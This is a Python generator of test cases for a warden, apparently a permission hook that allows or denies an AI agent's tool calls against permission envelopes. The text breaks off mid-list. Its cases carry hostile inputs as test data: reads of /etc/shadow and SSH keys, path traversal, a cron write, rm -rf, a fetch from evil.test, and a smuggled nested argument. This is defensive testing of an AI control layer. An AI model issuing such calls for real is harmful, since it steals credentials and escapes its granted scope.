"""Synthetic warden cases: hook payloads run through the Python warden, the oracle.

    uv run --no-sync python clients/warden_cases.py [--out clients/fixtures/warden]

Each case is one call of ``python -m opendaisugi.warden``: the argv, the raw
stdin, the warden root it starts from (registered envelopes, a disarm marker,
a config.yaml, an existing session tree), the environment, and what the
oracle did: exit code, stdout, stderr, and every line it wrote to the
audit log, the session tree, the captures mirror and the coppice socket.
Volatile values (times, latencies, random ids) are normalized so a case is
a pure function of its inputs; ``clients/warden_compare.py`` runs any other
warden binary against the same cases and compares structurally.

Every path in a case is fake (/work, /home/user) except the run's own
scratch directory, written as ``{ROOT}``. HOME is /home/user for every run,
so the floor and credential rules see the same home on every machine. The
cases hold no content from any real session and may be committed.

The file is content-addressed like the conformance corpus
(docs/spec/conformance.md): each case's ``id`` is the first 16 hex digits
of the SHA-256 of its canonical JSON without the ``id`` key, lines are
sorted by id, and a manifest pins the file's bytes.
"""

from __future__ import annotations

import argparse
import hashlib
import json
import os
import re
import shutil
import socket
import stat
import subprocess
import sys
import threading
import time
from pathlib import Path
from typing import Any

from fixture_paths import fixed_root

REPO = Path(__file__).resolve().parent.parent
FIXTURE_DIR = REPO / "clients" / "fixtures" / "warden"
# DAISUGI_WARDEN_SCRATCH lets two runs on one box keep apart: each run
# empties its own work directories as it goes.
SCRATCH = Path(
    os.environ.get("DAISUGI_WARDEN_SCRATCH") or Path.home() / "opendaisugi-scratch" / "2b" / "runs"
)
FAKE_HOME = "/home/user"
CASE_VERSION = 1


def python_warden_cmd() -> list[str]:
    return [sys.executable, "-m", "opendaisugi.warden"]


def base_env() -> dict[str, str]:
    """The environment every warden run starts from: a fake HOME, and the
    repo's own src first on the import path so the oracle is this tree's."""
    return {
        "HOME": FAKE_HOME,
        "PATH": "/usr/local/bin:/usr/bin:/bin",
        "PYTHONPATH": str(REPO / "src"),
        "CUDA_VISIBLE_DEVICES": "",
    }


def canonical_json(obj: Any) -> str:
    """Sorted keys, compact separators, and every non-ASCII character
    escaped: a warden case can hold a lone surrogate (it tests one), which
    raw UTF-8 cannot carry."""
    return json.dumps(obj, sort_keys=True, separators=(",", ":"), ensure_ascii=True)


def case_id(body: dict[str, Any]) -> str:
    return hashlib.sha256(canonical_json(body).encode("utf-8")).hexdigest()[:16]


# ---------------------------------------------------------------------------
# Running one case
# ---------------------------------------------------------------------------


class FakeCoppice:
    """A unix socket that records each line a warden sends and answers ok."""

    def __init__(self, path: Path) -> None:
        self.path = path
        self.lines: list[str] = []
        self.sock = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
        self.sock.bind(str(path))
        self.sock.listen(8)
        self.sock.settimeout(0.1)
        self._stop = False
        self.thread = threading.Thread(target=self._serve, daemon=True)
        self.thread.start()

    def _serve(self) -> None:
        while not self._stop:
            try:
                conn, _ = self.sock.accept()
            except (TimeoutError, OSError):
                continue
            with conn:
                conn.settimeout(1.0)
                buf = b""
                try:
                    while not buf.endswith(b"\n"):
                        chunk = conn.recv(65536)
                        if not chunk:
                            break
                        buf += chunk
                    conn.sendall(b'{"id": "r", "ok": true}\n')
                except OSError:
                    pass
                if buf:
                    self.lines.append(buf.decode("utf-8", "replace"))

    def close(self) -> list[str]:
        time.sleep(0.05)
        self._stop = True
        self.thread.join(1.0)
        self.sock.close()
        return self.lines


def floor_key(sock: str) -> str:
    """warden.agent_mode_floor: a floor's directory name under agents/."""
    return hashlib.sha256(os.fsencode(sock)).hexdigest()[:16]


def floor_paths(rel: str, case: dict[str, Any], root: str) -> str:
    """rel with {FLOOR} written as the floor key of the call's own socket
    (the case's COPPICE_SOCK, or the fake coppice socket), and
    {FLOOR=<sock>} as the key of that socket."""
    if "{FLOOR" not in rel:
        return rel
    own = (case.get("env") or {}).get("COPPICE_SOCK")
    if case.get("coppice"):
        own = str(Path(root) / "c.sock")
    own = (own or "").replace("{ROOT}", root)
    return re.sub(
        r"\{FLOOR(?:=([^}]*))?\}", lambda m: floor_key(m.group(1) if m.group(1) else own), rel
    )


def private_modes(warden_root: Path, keep: set[Path] | None = None) -> None:
    """Make the state under the warden root pass the warden's own-state check
    (GR-R-1) whatever the umask: directories 0700, regular files 0600. A
    path in ``keep`` has its mode set by the case, and stays. Links are
    left alone."""
    keep = keep or set()
    warden_root.chmod(0o700)
    for dirpath, dirnames, filenames in os.walk(warden_root):
        for name in dirnames:
            d = Path(dirpath) / name
            if not d.is_symlink() and d not in keep:
                d.chmod(0o700)
        for name in filenames:
            f = Path(dirpath) / name
            if f.is_symlink() or f in keep or not stat.S_ISREG(f.lstat().st_mode):
                continue
            f.chmod(0o600)


def init_repo(path: Path) -> None:
    """``path`` made a git repository with one commit, whatever the host's
    git configuration says."""
    path.mkdir(parents=True, exist_ok=True)
    env = {
        "PATH": base_env()["PATH"],
        "HOME": str(path.parent),
        "GIT_CONFIG_GLOBAL": "/dev/null",
        "GIT_CONFIG_NOSYSTEM": "1",
    }

    def git(*args: str) -> None:
        subprocess.run(  # noqa: S603, S607 - a fixture repository
            ["git", "-C", str(path), *args], env=env, check=True, capture_output=True
        )

    git("init", "-q")
    (path / "a.txt").write_text("one\n", encoding="utf-8")
    git("add", "a.txt")
    git("-c", "user.email=t@t", "-c", "user.name=t", "commit", "-q", "-m", "init")


def prepare(case: dict[str, Any], workdir: Path) -> tuple[list[str], bytes, dict[str, str]]:
    """Lay out the case's warden root under workdir and return argv, stdin
    and the environment for one run."""
    if workdir.exists():
        shutil.rmtree(workdir)
    root = str(workdir)
    data = workdir / "data"
    warden_root = data / "warden"
    warden_root.mkdir(parents=True)
    st = case["state"]
    if st.get("envelopes"):
        envd = warden_root / "envelopes"
        envd.mkdir()
        for name, body in st["envelopes"].items():
            (envd / f"{name}.json").write_text(body.replace("{ROOT}", root), encoding="utf-8")
    if st.get("disarmed"):
        (warden_root / "DISARMED").write_text("disarmed by operator\n", encoding="utf-8")
    if st.get("config") is not None:
        (data / "config.yaml").write_text(st["config"], encoding="utf-8")
    if st.get("operator"):
        # A present operator: this runner's own pid is alive for the run.
        (warden_root / "operator.json").write_text(
            json.dumps({"pid": os.getpid(), "at": 0}), encoding="utf-8"
        )
    explicit: set[Path] = set()
    for rel, spec in sorted((st.get("files") or {}).items()):
        # Files the call reads, under the run's own directory.
        f = workdir / floor_paths(rel, case, root)
        f.parent.mkdir(parents=True, exist_ok=True)
        if spec.get("dir"):
            f.mkdir(exist_ok=True)
        elif spec.get("fifo"):
            os.mkfifo(f)
        elif "symlink" in spec:
            os.symlink(spec["symlink"].replace("{ROOT}", root), f)
        elif "hardlink" in spec:
            # A second name for a file an earlier (sorted) entry made.
            os.link(workdir / floor_paths(spec["hardlink"], case, root), f)
        elif "hex" in spec:
            f.write_bytes(bytes.fromhex(spec["hex"]))
        elif "repeat" in spec:
            f.write_text(spec["repeat"] * spec["count"], encoding="utf-8")
        else:
            f.write_text(spec["text"], encoding="utf-8")
        if "mode" in spec:
            f.chmod(spec["mode"])
            explicit.add(f)
    # A work directory that is a git repository, for the cases that take a
    # checkpoint (--checkpoints needs a repository to snapshot).
    for rel in st.get("repos") or []:
        init_repo(workdir / rel)
    if st.get("grafts"):
        gd = warden_root / "grafts"
        gd.mkdir()
        for name, text in st["grafts"].items():
            (gd / name).parent.mkdir(parents=True, exist_ok=True)
            (gd / name).write_text(text, encoding="utf-8")
    if st.get("tier1") is not None:
        (data / "local_tier1.json").write_text(st["tier1"], encoding="utf-8")
    for sid, text in (st.get("sessions") or {}).items():
        sd = data / "sessions"
        sd.mkdir(exist_ok=True)
        (sd / f"{sid}.jsonl").write_text(text, encoding="utf-8")
    private_modes(warden_root, explicit)
    # Modes a case sets after the state is made private, by path under the run.
    for rel, mode in sorted((st.get("modes") or {}).items()):
        (workdir / rel).chmod(mode)
    # GR-R-1: the warden's own state behind a link. "root" puts the warden root
    # behind a symlink, "envelopes" does that to envelopes/, and "parent"
    # puts the whole data directory behind one (a link ABOVE the root,
    # which the warden follows).
    links = st.get("links") or {}
    if links.get("envelopes"):
        warden_root.joinpath("envelopes").rename(workdir / "real-envelopes")
        os.symlink(workdir / "real-envelopes", warden_root / "envelopes")
    # GR-R-10: the ask channel behind a link. "asks" and "answers" make the
    # directory a symlink to a real one of its own; "operator" does that to
    # operator.json; "grafts" to grafts/ (GR-R-1).
    for sub in ("asks", "answers"):
        if links.get(sub):
            (workdir / f"real-{sub}").mkdir(mode=0o700)
            (workdir / f"real-{sub}").chmod(0o700)
            os.symlink(workdir / f"real-{sub}", warden_root / sub)
    if links.get("operator"):
        (warden_root / "operator.json").rename(workdir / "real-operator.json")
        os.symlink(workdir / "real-operator.json", warden_root / "operator.json")
    if links.get("grafts"):
        warden_root.joinpath("grafts").rename(workdir / "real-grafts")
        os.symlink(workdir / "real-grafts", warden_root / "grafts")
    if links.get("checkpoint-state"):
        warden_root.joinpath("checkpoint-state").rename(workdir / "real-checkpoint-state")
        os.symlink(workdir / "real-checkpoint-state", warden_root / "checkpoint-state")
    if links.get("root"):
        warden_root.rename(workdir / "real-warden")
        os.symlink(workdir / "real-warden", warden_root)
    if links.get("parent"):
        data.rename(workdir / "real-data")
        os.symlink(workdir / "real-data", data)
    argv = [a.replace("{ROOT}", root) for a in case["argv"]]
    if case.get("stdin_hex"):
        stdin = bytes.fromhex(case["stdin_hex"])
    else:
        stdin = case["stdin"].replace("{ROOT}", root).encode("utf-8")
    env = base_env()
    env.update({k: v.replace("{ROOT}", root) for k, v in (case.get("env") or {}).items()})
    return argv, stdin, env


_HEX8 = re.compile(r"^[0-9a-f]{8}$")
_PLAN = re.compile(r"^plan_[0-9a-f]{8}$")
_ENV = re.compile(r"^env_[0-9a-f]{8}$")


# The warden cuts a record's detail and its verdict clause at this many
# characters (_state_report._DETAIL_MAX). A cut can fall inside a copy of
# the root; that part of a path is written as {ROOT-CUT}.
DETAIL_MAX = 200


def _cut_root(v: str, root: str) -> str:
    """v with a root cut short at its end written as {ROOT-CUT}. Only a
    string the warden cut (DETAIL_MAX long) is read so. A lone '/' is the
    same on every machine and is kept."""
    if len(v) != DETAIL_MAX or v.endswith(root):
        return v
    for k in range(len(root) - 1, 1, -1):
        if v.endswith(root[:k]):
            return v[:-k] + "{ROOT-CUT}"
    return v


def _norm_value(v: Any, root: str) -> Any:
    if isinstance(v, str):
        v = _cut_root(v, root).replace(root, "{ROOT}")
        if _PLAN.match(v):
            return "<plan>"
        if _ENV.match(v):
            return "<env>"
        return v
    if isinstance(v, list):
        return [_norm_value(x, root) for x in v]
    if isinstance(v, dict):
        return {k: _norm_value(x, root) for k, x in v.items()}
    return v


def _is_number(v: Any) -> bool:
    return isinstance(v, (int, float)) and not isinstance(v, bool)


def _stamp(row: dict[str, Any], keys: tuple[str, ...]) -> None:
    """Replace volatile numbers with a marker saying they were numbers."""
    for k in keys:
        if k in row:
            row[k] = "<num>" if _is_number(row[k]) else f"<not a number: {row[k]!r}>"


def _read_jsonl(path: Path) -> list[Any]:
    out = []
    for line in path.read_text(encoding="utf-8").splitlines():
        if not line.strip():
            continue
        try:
            out.append(json.loads(line))
        except json.JSONDecodeError:
            out.append({"<unparseable line>": line})
    return out


def observe(workdir: Path, proc: subprocess.CompletedProcess, coppice: list[str]) -> dict[str, Any]:
    """Everything a run did, normalized."""
    root = str(workdir)
    data = workdir / "data"
    audit = []
    for f in sorted((data / "warden" / "audit").glob("*.jsonl")):
        for rec in _read_jsonl(f):
            if isinstance(rec, dict):
                _stamp(rec, ("at", "elapsed_ms"))
            audit.append({"file": f.name, "record": _norm_value(rec, root)})
    tree: dict[str, list[Any]] = {}
    for f in sorted((data / "sessions").glob("*.jsonl")) if (data / "sessions").exists() else []:
        ids: dict[str, str] = {}
        rows = []
        for row in _read_jsonl(f):
            if isinstance(row, dict):
                _stamp(row, ("ts", "latencyMs"))
                if isinstance(row.get("ask"), dict):
                    # An answered ask's deadline is a clock time.
                    _stamp(row["ask"], ("deadline",))
                for k in ("id", "parentId", "leafId"):
                    if isinstance(row.get(k), str) and _HEX8.match(row[k]):
                        row[k] = ids.setdefault(row[k], f"#{len(ids) + 1}")
            if isinstance(row, dict) and row.get("type") == "checkpoint":
                # A commit id and the ref's entry id are random per run.
                row["commit"] = "<commit>"
                if isinstance(row.get("ref"), str):
                    row["ref"] = re.sub(r"/[0-9a-f]{8}$", "/<entry>", row["ref"])
            rows.append(_norm_value(row, root))
        tree[f.name] = rows
    captures: dict[str, list[Any]] = {}
    capd = workdir / "captures"
    for f in sorted(capd.glob("*.jsonl")) if capd.exists() else []:
        rows = []
        for row in _read_jsonl(f):
            if isinstance(row, dict):
                _stamp(row, ("captured_at",))
            rows.append(_norm_value(row, root))
        captures[f.name] = rows
    sent = []
    for line in coppice:
        try:
            msg = json.loads(line)
            if isinstance(msg, dict) and isinstance(msg.get("event"), dict):
                _stamp(msg["event"], ("ts",))
            sent.append(_norm_value(msg, root))
        except json.JSONDecodeError:
            sent.append({"<unparseable line>": line})
    out = {
        "exit": proc.returncode,
        "stdout": proc.stdout.decode("utf-8", "replace").replace(root, "{ROOT}"),
        "stderr": proc.stderr.decode("utf-8", "replace").replace(root, "{ROOT}"),
        "audit": audit,
        "tree": tree,
        "captures": captures,
        "coppice": sent,
    }
    # Only a run that has a checkpoint-state directory (GR-R-9), so every
    # other case is as it was: what the warden left there, link or file.
    cp = data / "warden" / "checkpoint-state"
    if cp.exists():
        state: dict[str, Any] = {"dir_is_link": cp.is_symlink(), "files": {}}
        for e in sorted(os.scandir(cp), key=lambda x: x.name):
            lst = os.lstat(e.path)
            ent: dict[str, Any] = {
                "link": stat.S_ISLNK(lst.st_mode),
                "mode": oct(stat.S_IMODE(lst.st_mode)),
            }
            if stat.S_ISREG(lst.st_mode):
                ent["text"] = Path(e.path).read_text(encoding="utf-8")
            state["files"][e.name] = ent
        out["checkpoint_state"] = state
        # What a link at the state file or directory points to must be as
        # the case left it: nothing was written through the link.
        for rel in ("real-checkpoint-state", "real-state.json"):
            real = workdir / rel
            if real.is_dir():
                state["real_dir"] = sorted(p.name for p in real.iterdir())
            elif real.exists():
                state["real_file"] = real.read_text(encoding="utf-8")
    return out


class FakeOperator:
    """Answers the ask a warden posts, once, as ask.answer does: the answer
    echoes the posted ask's nonce, so the warden honors it."""

    def __init__(self, warden_root: Path, spec: dict[str, Any]) -> None:
        self.warden_root = warden_root
        self.spec = spec
        self._stop = False
        self.thread = threading.Thread(target=self._run, daemon=True)
        self.thread.start()

    def _run(self) -> None:
        tid = self.spec["tool_use_id"]
        ask = self.warden_root / "asks" / f"{tid}.json"
        while not self._stop:
            try:
                body = json.loads(ask.read_text(encoding="utf-8"))
            except (OSError, ValueError):
                time.sleep(0.01)
                continue
            answer = {"toolUseId": tid, **self.spec["answer"], "nonce": body.get("nonce")}
            d = self.warden_root / "answers"
            d.mkdir(mode=0o700, exist_ok=True)
            # The warden reads only what group and other cannot write
            # (GR-R-1, GR-R-10), whatever the runner's umask.
            d.chmod(0o700)
            plant = self.spec.get("plant")
            if plant is not None:
                self._plant(d / f"{tid}.json", json.dumps(answer), plant)
                return
            tmp = d / f".{tid}.tmp"
            tmp.write_text(json.dumps(answer), encoding="utf-8")
            tmp.chmod(0o600)
            os.replace(tmp, d / f"{tid}.json")
            return

    def _plant(self, target: Path, text: str, plant: str) -> None:
        """The in-place mode: what a workspace write can do to the answer
        NAME, where os.replace of a temp file would replace the link, the
        second name or the mode and test nothing. The answer's content is
        right (the ask's nonce); only what stands at the name differs."""
        elsewhere = self.warden_root.parent.parent / (
            "real-answer.json" if plant == "symlink" else "zz-second-name"
        )
        if plant == "symlink":
            elsewhere.write_text(text, encoding="utf-8")
            elsewhere.chmod(0o600)
            os.symlink(elsewhere, target)
        elif plant == "hardlink":
            elsewhere.write_text(text, encoding="utf-8")
            elsewhere.chmod(0o600)
            os.link(elsewhere, target)
        elif plant == "group_writable":
            # The mode is set before any content is written: a warden that
            # reads between a create and a later chmod would see a sound file.
            fd = os.open(target, os.O_WRONLY | os.O_CREAT | os.O_EXCL, 0o664)
            os.fchmod(fd, 0o664)
            with os.fdopen(fd, "w", encoding="utf-8") as f:
                f.write(text)
        else:
            raise ValueError(plant)

    def close(self) -> None:
        self._stop = True
        self.thread.join(1.0)


def run_case(
    case: dict[str, Any], cmd: list[str], workdir: Path, extra_env: dict[str, str] | None = None
) -> tuple[dict[str, Any], float]:
    """Run one case through one warden command; return (observed, seconds)."""
    argv, stdin, env = prepare(case, workdir)
    if extra_env:
        env.update(extra_env)
    operator = None
    if case["state"].get("operator"):
        operator = FakeOperator(workdir / "data" / "warden", case["state"]["operator"])
    server = None
    if case.get("coppice"):
        sock = workdir / "c.sock"
        env["COPPICE_SOCK"] = str(sock)
        # A case that names its own pane keeps it (the agent mode cases).
        if "COPPICE_PANE" not in (case.get("env") or {}):
            env["COPPICE_PANE"] = "pane-7"
        server = FakeCoppice(sock)
    try:
        t0 = time.perf_counter()
        proc = subprocess.run(  # noqa: S603 - the warden under test
            cmd + argv,
            input=stdin,
            capture_output=True,
            env=env,
            cwd=workdir,
            timeout=120,
            check=False,
        )
        elapsed = time.perf_counter() - t0
    finally:
        sent = server.close() if server else []
        if operator is not None:
            operator.close()
    return observe(workdir, proc, sent), elapsed


def summary(obs: dict[str, Any]) -> dict[str, Any]:
    """The verdict fields of an observation: what the host was told and
    what the warden logged it decided."""
    last = obs["audit"][-1]["record"] if obs["audit"] else {}
    return {
        "exit": obs["exit"],
        "host_verdict": host_verdict(obs),
        "allow": last.get("allow"),
        "would_deny": last.get("would_deny"),
        "tier": last.get("tier"),
        "reason": last.get("reason"),
    }


def host_verdict(obs: dict[str, Any]) -> str:
    """allow, ask or deny, as the host reads the contract. Only Claude
    Code's hookSpecificOutput carries ask."""
    if obs["exit"] != 0:
        return "deny"
    out = obs["stdout"].strip()
    try:
        body = json.loads(out) if out else {}
    except json.JSONDecodeError:
        return "deny"
    hso = body.get("hookSpecificOutput") if isinstance(body, dict) else None
    if isinstance(hso, dict) and hso.get("permissionDecision") in ("ask", "deny"):
        return str(hso["permissionDecision"])
    if isinstance(body, dict) and (
        body.get("decision") == "block"
        or body.get("action") == "block"
        or body.get("block") is True
    ):
        return "deny"
    return "allow"


# ---------------------------------------------------------------------------
# The cases
# ---------------------------------------------------------------------------

ALLOW = ["cat", "cd", "echo", "git", "grep", "head", "ls", "pwd", "wc", "sort"]


def envelope(eid: str | None = "env_base", **perms: Any) -> dict[str, Any]:
    p: dict[str, Any] = {
        "file_read": ["/work/**"],
        "file_write": ["/work/**"],
        "shell": True,
        "shell_allowlist": ALLOW,
        "network": False,
        "mcp_allowlist": ["github/*"],
        "max_execution_time_s": 60,
        "max_output_size_mb": 20,
    }
    top = {
        k: perms.pop(k)
        for k in list(perms)
        if k in ("stakes", "shell_interpreter_policy", "invariants", "postconditions", "deadline")
    }
    p.update(perms)
    env: dict[str, Any] = {
        "generated_by": "warden_cases",
        "task": "synthetic warden case",
        "permissions": p,
    }
    if eid is not None:
        env["id"] = eid
    env.update(top)
    return env


BASE = {"default": envelope()}

# A user pack that names the rank_vote and task_label matchers. The shipped
# default holds neither rule; the cases that check those matchers' reading
# of a line install this pack, so each keeps its answer.
PACK = {
    "data/warden/policy/user.json": {
        "text": json.dumps(
            {
                "version": 1,
                "rules": [
                    {
                        "id": "rank-vote",
                        "match": "rank_vote",
                        "decision": "deny",
                        "reason": "only the owner records a ranking vote. Record it yourself.",
                    },
                    {
                        "id": "task-label",
                        "match": "task_label",
                        "decision": "deny",
                        "reason": "only the operator labels a task's outcome. Label it yourself.",
                    },
                ],
            }
        )
    }
}


def payload(
    tool: str | None, inp: Any = None, *, sid: Any = "s1", cwd: Any = "/work", **extra: Any
) -> str:
    p: dict[str, Any] = {}
    if sid is not None:
        p["session_id"] = sid
    if tool is not None:
        p["tool_name"] = tool
    if inp is not None:
        p["tool_input"] = inp
    if cwd is not None:
        p["cwd"] = cwd
    p.update(extra)
    return json.dumps(p)


def bash(cmd: str, **kw: Any) -> str:
    return payload("Bash", {"command": cmd}, **kw)


def mk(
    name: str,
    stdin: str,
    *,
    mode: str | None = "enforce",
    fmt: str = "claude",
    envelopes: dict[str, Any] | None = None,
    disarmed: bool = False,
    config: str | None = None,
    sessions: dict[str, str] | None = None,
    env: dict[str, str] | None = None,
    pin: str | None = None,
    captures: bool = False,
    coppice: bool = False,
    extra_args: list[str] | None = None,
    tags: list[str] | None = None,
    operator: dict[str, Any] | None = None,
    files: dict[str, Any] | None = None,
    grafts: dict[str, Any] | None = None,
    tier1: Any = None,
    links: dict[str, bool] | None = None,
    modes: dict[str, int] | None = None,
    repos: list[str] | None = None,
) -> dict[str, Any]:
    argv: list[str] = []
    if mode is not None:
        argv += ["--mode", mode]
    argv += ["--root", "{ROOT}/data/warden", "--format", fmt, "--verify-timeout", "5.0"]
    if pin is not None:
        argv += ["--session", pin]
    if captures:
        argv += ["--captures-root", "{ROOT}/captures"]
    argv += extra_args or []
    return {
        "kind": "warden",
        "v": CASE_VERSION,
        "name": name,
        "tags": tags or [],
        "argv": argv,
        "stdin": stdin,
        "env": env or {},
        "coppice": coppice,
        "state": {
            # Envelope files are kept as text: their key order is part of
            # what the warden reads, and the case file sorts keys.
            "envelopes": {
                k: v if isinstance(v, str) else json.dumps(v, indent=2)
                for k, v in (BASE if envelopes is None else envelopes).items()
            },
            "disarmed": disarmed,
            "config": config,
            "sessions": sessions or {},
            **({"operator": operator} if operator else {}),
            # Only when a case has them, so every other case's id stays.
            **({"files": files} if files else {}),
            **({"links": links} if links else {}),
            **({"modes": modes} if modes else {}),
            **({"repos": repos} if repos else {}),
            **(
                {
                    "grafts": {
                        k: v if isinstance(v, str) else json.dumps(v) for k, v in grafts.items()
                    }
                }
                if grafts
                else {}
            ),
            **(
                {"tier1": tier1 if isinstance(tier1, str) else json.dumps(tier1)}
                if tier1 is not None
                else {}
            ),
        },
    }


def build_cases() -> list[dict[str, Any]]:
    C: list[dict[str, Any]] = []
    add = C.append
    WS = {"CLAUDE_PROJECT_DIR": "/work"}

    # -- tool kinds the classifier maps, both modes ------------------------
    for mode in ("enforce", "audit"):
        add(
            mk(
                f"read inside ({mode})",
                payload("Read", {"file_path": "/work/a.txt"}),
                mode=mode,
                tags=["read"],
            )
        )
        add(
            mk(
                f"read outside ({mode})",
                payload("Read", {"file_path": "/etc/passwd"}),
                mode=mode,
                tags=["read"],
            )
        )
        add(
            mk(
                f"write outside ({mode})",
                payload("Write", {"file_path": "/etc/cron.d/x", "content": "x"}),
                mode=mode,
                tags=["write"],
            )
        )
        add(
            mk(
                f"bash allowlist miss ({mode})",
                bash("rm -rf /work/build"),
                mode=mode,
                tags=["shell"],
            )
        )
        add(
            mk(
                f"unknown tool ({mode})",
                payload("TodoWrite", {"todos": []}),
                mode=mode,
                tags=["unknown"],
            )
        )
    add(mk("glob inside", payload("Glob", {"pattern": "/work/**/*.py"}), tags=["read"]))
    add(mk("grep path", payload("Grep", {"pattern": "x", "path": "/work/src"}), tags=["read"]))
    add(
        mk(
            "edit inside",
            payload("Edit", {"file_path": "/work/a.py", "old_string": "a", "new_string": "b"}),
            tags=["edit"],
        )
    )
    add(
        mk(
            "multiedit outside",
            payload("MultiEdit", {"file_path": "/tmp/a.py", "edits": []}),
            tags=["edit"],
        )
    )
    add(
        mk(
            "write inside",
            payload("Write", {"file_path": "/work/new.txt", "content": "hello"}),
            tags=["write"],
        )
    )
    add(
        mk(
            "write list content",
            payload("Write", {"file_path": "/work/n.txt", "content": ["a", "b"]}),
            captures=True,
            tags=["write"],
        )
    )
    add(
        mk(
            "write numeric content",
            payload("Write", {"file_path": "/work/n.txt", "content": 5}),
            tags=["write", "malformed"],
        )
    )
    add(mk("bash allowlist hit", bash("git status"), tags=["shell"]))
    add(mk("bash env prefix", bash("FOO=1 BAR=2 ls -la"), tags=["shell"]))
    add(mk("bash comment only", bash("# nothing to run"), tags=["shell"]))
    add(mk("bash empty command", bash("   "), tags=["shell"]))
    add(mk("bash cmd key", payload("Bash", {"cmd": "ls"}), tags=["shell"]))
    add(
        mk(
            "webfetch denied",
            payload("WebFetch", {"url": "https://example.com/x"}),
            tags=["network"],
        )
    )
    add(
        mk(
            "webfetch allowed host",
            payload("WebFetch", {"url": "https://Example.com/x"}),
            envelopes={"default": envelope(network=True, network_hosts=["example.com"])},
            tags=["network"],
        )
    )
    add(
        mk(
            "webfetch other host",
            payload("WebFetch", {"url": "https://evil.test/x"}),
            envelopes={"default": envelope(network=True, network_hosts=["example.com"])},
            tags=["network"],
        )
    )
    add(
        mk(
            "webfetch file scheme",
            payload("WebFetch", {"url": "file:///etc/passwd"}),
            envelopes={"default": envelope(network=True)},
            tags=["network"],
        )
    )
    add(
        mk(
            "websearch query",
            payload("WebSearch", {"query": "openDaisugi warden"}),
            envelopes={"default": envelope(network=True)},
            tags=["network"],
        )
    )
    add(
        mk(
            "webfetch bracket host",
            payload("WebFetch", {"url": "http://[::1]:8080/"}),
            envelopes={"default": envelope(network=True)},
            tags=["network"],
        )
    )
    add(mk("mcp allowed", payload("mcp__github__get_issue", {"number": 3}), tags=["mcp"]))
    add(mk("mcp denied", payload("mcp__slack__post", {"text": "hi"}), tags=["mcp"]))
    add(mk("mcp nested tool name", payload("mcp__github__list__issues", {}), tags=["mcp"]))
    add(mk("mcp malformed name", payload("mcp__", {}), tags=["mcp", "unknown"]))
    add(mk("mcp list input", payload("mcp__github__x", ["a"]), tags=["mcp"]))

    # sprig's Pando tools: reads of the memory, sent under the pando MCP
    # server's names. An envelope that lists them lets them run; any other
    # envelope denies them, and no envelope lets a write through by name.
    pando_reads = envelope(mcp_allowlist=["pando/recall", "pando/zoom", "pando/date"])
    for tool, inp in (
        ("recall", {"query": "ADR-0023"}),
        ("zoom", {"id": 0, "n": 1}),
        ("date", {"id": 0}),
    ):
        add(
            mk(
                f"sprig pando {tool} listed",
                payload(f"mcp__pando__{tool}", inp),
                envelopes={"default": pando_reads},
                tags=["mcp", "pando"],
            )
        )
        add(
            mk(
                f"sprig pando {tool} not listed",
                payload(f"mcp__pando__{tool}", inp),
                tags=["mcp", "pando"],
            )
        )
    add(
        mk(
            "sprig pando append not listed",
            payload("mcp__pando__append", {"text": "x"}),
            envelopes={"default": pando_reads},
            tags=["mcp", "pando"],
        )
    )

    # -- argument rules (mcp_rules, MP-1 to MP-10) -------------------------
    mcp_rules = [
        {
            "tool": "github/get_issue",
            "args": [
                {"op": "in_set", "path": "repo", "values": ["acme/app"]},
                {"op": "numeric_range", "path": "number", "min": 1, "max": 100000},
            ],
        },
        {"tool": "fs/read_file", "args": [{"op": "path_in", "path": "path", "scope": "file_read"}]},
        {
            "tool": "fs/read_many",
            "args": [{"op": "path_in", "path": "paths", "scope": "file_read"}],
        },
        {
            "tool": "fs/write_file",
            "args": [{"op": "path_in", "path": "path", "scope": "file_write"}],
        },
        {
            "tool": "opencode/github_get_issue",
            "args": [{"op": "in_set", "path": "repo", "values": ["acme/app"]}],
        },
        {"tool": "kind/in", "args": [{"op": "in_set", "path": "n", "values": [1]}]},
        {"tool": "kind/eq", "args": [{"op": "equals", "path": "b", "value": True}]},
        {"tool": "glob/*", "args": [{"op": "exists", "path": "q"}]},
        {
            "tool": "glob/one",
            "args": [{"op": "equals", "path": "q", "value": "a"}],
            "known": ["q", "r"],
        },
    ]
    ra = {
        "default": envelope(
            mcp_allowlist=["fs/other", "fs/list_dir"],
            mcp_rules=mcp_rules,
            file_write=["/work/out/**"],
        )
    }
    ra_empty = {"default": envelope(mcp_allowlist=[], mcp_rules=mcp_rules[:1])}

    def ra_case(name: str, stdin: str, **kw: Any) -> None:
        kw.setdefault("envelopes", ra)
        add(mk(name, stdin, tags=["mcp", "mcp-args"], **kw))

    gi = "mcp__github__get_issue"
    ra_case("mcp rule allowed", payload(gi, {"repo": "acme/app", "number": 3}))
    ra_case("mcp rule in_set denied", payload(gi, {"repo": "evil/app", "number": 3}))
    ra_case("mcp rule unknown key", payload(gi, {"repo": "acme/app", "number": 3, "body": "x"}))
    ra_case(
        "mcp rule nested smuggle",
        payload(gi, {"repo": "acme/app", "number": 3, "opts": {"path": "/etc/shadow"}}),
    )
    ra_case("mcp rule list input", payload(gi, ["acme/app", 3]))
    ra_case("mcp rule missing arg", payload(gi, {"number": 3}))
    ra_case("mcp rule bool as one", payload(gi, {"repo": "acme/app", "number": True}))
    ra_case("mcp rule in_set bool vs int", payload("mcp__kind__in", {"n": True}))
    ra_case("mcp rule in_set int", payload("mcp__kind__in", {"n": 1}))
    ra_case("mcp rule equals int vs bool", payload("mcp__kind__eq", {"b": 1}))
    ra_case("mcp rule equals bool", payload("mcp__kind__eq", {"b": True}))
    ra_case("mcp rule numeric string", payload(gi, {"repo": "acme/app", "number": "3"}))
    ra_case(
        "mcp rule without allowlist",
        payload(gi, {"repo": "acme/app", "number": 3}),
        envelopes=ra_empty,
    )
    ra_case(
        "mcp allowlist name alone many args",
        payload("mcp__fs__other", {"a": 1, "b": [1, 2], "c": {"d": "e"}, "text": "acme/app"}),
    )
    rf = "mcp__fs__read_file"
    ra_case("mcp path_in inside", payload(rf, {"path": "/work/src/a.py"}))
    ra_case("mcp path_in relative inside", payload(rf, {"path": "src/a.py"}))
    ra_case("mcp path_in outside", payload(rf, {"path": "/etc/passwd"}))
    ra_case("mcp path_in dotdot", payload(rf, {"path": "/work/../etc/passwd"}))
    ra_case(
        "mcp path_in relative escape", payload(rf, {"path": "../../etc/passwd"}, cwd="/work/sub")
    )
    ra_case("mcp path_in tilde", payload(rf, {"path": "~/.ssh/id_ed25519"}))
    # Owner, 2026-11-03: path_in takes absolute paths only. A relative value
    # under "not" is refused too, never admitted by a false.
    neg = {
        "default": envelope(
            mcp_rules=[
                {
                    "tool": "fs/read_file",
                    "args": [
